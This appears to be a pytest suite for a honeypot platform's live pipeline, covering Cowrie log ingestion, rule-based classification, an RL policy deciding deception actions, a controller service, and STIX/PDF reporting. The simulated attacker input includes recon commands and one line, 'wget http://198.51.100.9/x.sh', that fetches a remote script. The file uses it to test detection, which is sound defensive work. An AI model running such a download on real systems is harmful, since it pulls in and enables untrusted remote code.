"""Audit remediation F-01/F-03/F-04/F-21: the live vertical slice, end to end, without torch or Docker.

Cowrie JSONL -> LogFollower -> LivePipeline (checkpoint -> ClassifierRouter on the rule fallback -> Observation
Builder -> frozen RB-2 policy masked to the verified actions) -> controller service over HTTP (202, then the final
result) -> RLController -> CowrieHttpAdapter -> a fake Cowrie extension over HTTP. Then the session closes: classify
at close, finalize, STIX 2.1 + PDF report, and the AI Core read API serves all of it.
"""
import json
import threading
import time
import urllib.request
from http.server import ThreadingHTTPServer

import pytest

from ai_core.api.server import ApiContext, make_server
from ai_core.config import Settings
from ai_core.orchestrator.controller_client import ControllerClient
from ai_core.persistence import connect, init_schema
from ai_core.reports import pdf, stix
from ai_core.service import ServiceSettings, build
from controller import RLController
from controller.cowrie_http_adapter import CowrieHttpAdapter
from controller.service import ControllerService, make_handler
from controller.session_status import HttpSessionStatus
from controller.store import SqliteControllerStore
from tests.classifier_fakes import MISSING, make_router
from tests.conftest import line, make_event
from tests.controller_fakes import FAKE_TOKEN, FakeExtensionServer

SID = "a1b2c3d4e5f6"
RECON = ["uname -a", "cat /proc/cpuinfo", "free -m", "whoami", "id", "ls -la", "pwd", "w", "uptime", "ps aux",
         "df -h", "hostname", "cat /etc/issue", "lscpu", "ifconfig"]


def serve(server):
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()
    return f"http://127.0.0.1:{server.server_address[1]}"


def get(url):
    with urllib.request.urlopen(url, timeout=5) as r:
        return r.status, r.read()


@pytest.fixture
def lab(tmp_path):
    ext = FakeExtensionServer().start()
    ext.live.add(SID)
    db = tmp_path / "db" / "platform.sqlite3"
    db.parent.mkdir()
    conn = connect(db)
    init_schema(conn)
    api_ctx = ApiContext(db, report_dir=tmp_path / "reports")
    api = make_server(api_ctx, "127.0.0.1", 0)
    api_url = serve(api)
    store = SqliteControllerStore(tmp_path / "controller.sqlite3")
    ctrl = RLController(CowrieHttpAdapter(ext.base_url, FAKE_TOKEN, timeout_s=2.0),
                        session_status=HttpSessionStatus(api_url), audit=store, store=store)
    svc = ControllerService(ctrl, store)
    csrv = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(svc))
    ctrl_url = serve(csrv)
    yield {"ext": ext, "conn": conn, "db": db, "api_url": api_url, "ctrl_url": ctrl_url, "tmp": tmp_path,
           "store": store, "api_ctx": api_ctx, "ctrl": ctrl}
    csrv.shutdown(); api.shutdown(); svc.stop(); ext.stop(); conn.close()


def wire(lab, mode="act"):
    settings = Settings.from_env({"COWRIE_LOG_DIR": str(lab["tmp"]), "DATABASE_DIR": str(lab["db"].parent)})
    svc = ServiceSettings.from_env({"ORCHESTRATOR_MODE": mode, "CONTROLLER_URL": lab["ctrl_url"],
                                    "REPORT_DIR": str(lab["tmp"] / "reports")})
    router_factory = lambda: make_router(check_exc=MISSING)[0]          # noqa: E731 - rule fallback, real rules
    follower, pipeline, reports, api_ctx = build(settings, svc, lab["conn"], router_factory=router_factory)
    lab["api_ctx"].status_provider = api_ctx.status_provider
    return follower, pipeline


def write(path, events):
    with open(path, "ab") as f:
        for e in events:
            f.write(line(e))


def session_events(cmds, start=0):
    return [make_event(session=SID, ts=f"2026-11-19T10:00:{start + i:02d}.000000Z", input=c) for i, c in enumerate(cmds)]


def test_live_slice_classifies_decides_applies_reports_and_serves(lab):
    log = lab["tmp"] / "cowrie.json"
    write(log, [make_event(session=SID, eventid="cowrie.session.connect", ts="2026-11-19T09:59:59.000000Z")])
    follower, pipeline = wire(lab)
    write(log, session_events(RECON[:14]))
    follower.replay()
    conn = lab["conn"]
    assert conn.execute("SELECT COUNT(*) FROM predictions").fetchone()[0] == 0        # before the checkpoint (D-072)
    assert conn.execute("SELECT COUNT(*) FROM rl_decisions").fetchone()[0] == 0       # no decision without one (F-21)

    write(log, session_events([RECON[14], "wget http://198.51.100.9/x.sh"], start=14))
    follower.replay()
    pred = dict(conn.execute("SELECT * FROM predictions").fetchone())
    assert (pred["trigger"], pred["method"], pred["status"]) == ("first_checkpoint", "rule_fallback", "degraded")
    d = dict(conn.execute("SELECT * FROM rl_decisions").fetchone())
    obs = json.loads(d["observation_json"])
    assert obs["observation"]["features"]["behavioral_risk"] == "RISKY"              # wget -> B-DL-001
    assert (d["policy_id"], d["selected_action"], d["submitted"], d["mode"]) == ("RB-2", 1, 1, "act")
    r = dict(conn.execute("SELECT * FROM action_results").fetchone())
    assert (r["status"], r["result_code"]) == ("applied", "profile_applied")
    assert lab["ext"].entries[SID] == "SAFE_BASELINE"                                # the extension really changed

    # the controller kept its result durably and answers GET with the final record
    status, body = get(f"{lab['ctrl_url']}/api/v1/actions/{d['decision_id']}")
    assert status == 200 and json.loads(body)["status"] == "applied"

    # the session closes: classify at close, finalize, report
    write(log, [make_event(session=SID, eventid="cowrie.session.closed", ts="2026-11-19T10:01:00.000000Z",
                           duration_ms=61000)])
    follower.replay()
    assert conn.execute("SELECT trigger FROM predictions ORDER BY rowid DESC").fetchone()[0] == "close"
    assert conn.execute("SELECT COUNT(*) FROM session_finalization").fetchone()[0] == 1
    rep = dict(conn.execute("SELECT * FROM reports").fetchone())
    bundle = json.loads((lab["tmp"] / "reports" / rep["stix_path"]).read_text())
    assert stix.validate_bundle(bundle) == []
    text = pdf.extract_text((lab["tmp"] / "reports" / rep["pdf_path"]).read_bytes())
    note = next(o for o in bundle["objects"] if o["type"] == "note")
    assert "10.77.10.20" in text and "10.77.10.20" in json.dumps(bundle)                # T14: same facts in both
    assert note["x_cdp_content_sha256"] == rep["content_sha256"] and rep["content_sha256"] in text
    assert set(note["x_cdp_intent_labels"]) <= {"Discovery", "Execution", "Persistence", "Defense Evasion"}

    # the read API shows the lifecycle
    _, body = get(f"{lab['api_url']}/api/v1/sessions/{SID}")
    detail = json.loads(body)
    assert detail["status"] == "closed" and detail["report"]["report_id"] == rep["report_id"]
    assert [x["result_status"] for x in detail["decisions"]] == ["applied"]
    _, body = get(f"{lab['api_url']}/api/v1/sessions?status=closed")
    assert [i["session_id"] for i in json.loads(body)["items"]] == [SID]
    status, data = get(f"{lab['api_url']}/api/v1/reports/{rep['report_id']}/download?format=pdf")
    assert status == 200 and data.startswith(b"%PDF-1.4")

    # replaying everything again changes nothing (idempotent reports, no new decisions)
    n = conn.execute("SELECT COUNT(*) FROM rl_decisions").fetchone()[0]
    follower.replay()
    assert conn.execute("SELECT COUNT(*) FROM rl_decisions").fetchone()[0] == n
    assert conn.execute("SELECT COUNT(*) FROM reports").fetchone()[0] == 1


def test_shadow_mode_decides_but_never_submits(lab):
    log = lab["tmp"] / "cowrie.json"
    follower, pipeline = wire(lab, mode="shadow")
    write(log, session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    d = dict(lab["conn"].execute("SELECT * FROM rl_decisions").fetchone())
    assert (d["mode"], d["submitted"]) == ("shadow", 0)
    assert lab["conn"].execute("SELECT COUNT(*) FROM action_results").fetchone()[0] == 0
    assert SID not in lab["ext"].entries


def test_unverified_profiles_are_never_submitted(lab):
    log = lab["tmp"] / "cowrie.json"
    lab["ext"].hook_ok = False                       # the extension reports its hook disabled: nothing is verified
    lab["ctrl"].adapter.health(force=True)           # skip the adapter's 5 s health cache
    follower, pipeline = wire(lab)
    write(log, session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    d = dict(lab["conn"].execute("SELECT * FROM rl_decisions").fetchone())
    assert (d["table_action"], d["selected_action"], d["selection_source"]) == (1, 0, "no_op_masked")
    assert d["submitted"] == 0 and lab["conn"].execute("SELECT COUNT(*) FROM action_results").fetchone()[0] == 0


def test_controller_down_is_recorded_and_ingestion_continues(lab, monkeypatch):
    log = lab["tmp"] / "cowrie.json"
    follower, pipeline = wire(lab)
    pipeline.controller = ControllerClient("http://127.0.0.1:9", timeout_s=0.5)
    monkeypatch.setattr(pipeline, "supported_actions", lambda: frozenset({0, 1, 2, 8}))
    write(log, session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    r = dict(lab["conn"].execute("SELECT * FROM action_results").fetchone())
    assert (r["status"], r["result_code"]) == ("failed", "controller_unreachable")
    assert lab["conn"].execute("SELECT command_count FROM sessions").fetchone()[0] == 16
